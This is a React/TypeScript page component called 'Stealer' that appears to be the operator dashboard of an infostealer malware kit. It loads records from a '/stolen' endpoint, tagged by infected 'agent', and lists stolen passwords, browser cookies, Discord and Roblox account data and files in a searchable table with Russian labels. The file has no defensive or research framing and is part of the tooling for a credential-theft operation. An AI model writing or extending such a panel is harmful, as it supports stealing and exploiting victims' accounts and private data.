import { useEffect, useMemo, useState } from "react";
import { get } from "../api/http";
import { Glass } from "../components/Glass";

type Row = { id: string; agent_id: string; type: string; domain: string | null; data: Record<string, string>; created_at: string };

const TABS = [
  ["passwords", "Пароли"],
  ["cookies", "Куки"],
  ["discord", "Discord"],
  ["roblox", "Roblox"],
  ["files", "Файлы"],
] as const;

export default function Stealer() {
  const [tab, setTab] = useState<string>("passwords");
  const [rows, setRows] = useState<Row[]>([]);
  const [query, setQuery] = useState("");

  useEffect(() => {
    get<Row[]>(`/stolen?type=${tab}&limit=500`).then(setRows).catch(() => setRows([]));
  }, [tab]);

  const filtered = useMemo(
    () => rows.filter((r) => !query || JSON.stringify(r).toLowerCase().includes(query.toLowerCase())),
    [rows, query],
  );

  const columns = useMemo(() => Object.keys(rows[0]?.data ?? {}), [rows]);

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap items-center gap-2">
        {TABS.map(([key, label]) => (
          <button key={key} className={`tab ${tab === key ? "tab-active" : ""}`} onClick={() => setTab(key)}>{label}</button>
        ))}
        <input className="field ml-auto max-w-xs" placeholder="Поиск по домену/логину" value={query} onChange={(e) => setQuery(e.target.value)} />
      </div>

      <Glass className="overflow-hidden p-0">
        <div className="max-h-[70vh] overflow-auto">
          <table className="w-full text-left text-xs">
            <thead className="sticky top-0 bg-black/70 backdrop-blur">
              <tr>
                <th className="px-3 py-2 font-medium text-zinc-500">домен</th>
                {columns.map((c) => (
                  <th key={c} className="px-3 py-2 font-medium text-zinc-500">{c}</th>
                ))}
              </tr>
            </thead>
            <tbody>
              {filtered.map((r) => (
                <tr key={r.id} className="border-t border-white/5 hover:bg-white/[0.03]">
                  <td className="max-w-[220px] truncate px-3 py-1.5 font-mono text-cyan/70">{r.domain ?? "—"}</td>
                  {columns.map((c) => (
                    <td key={c} className="max-w-[320px] truncate px-3 py-1.5 font-mono">{r.data[c]}</td>
                  ))}
                </tr>
              ))}
              {filtered.length === 0 && (
                <tr><td colSpan={columns.length + 1} className="px-3 py-10 text-center text-zinc-500">Пусто</td></tr>
              )}
            </tbody>
          </table>
        </div>
      </Glass>
    </div>
  );
}
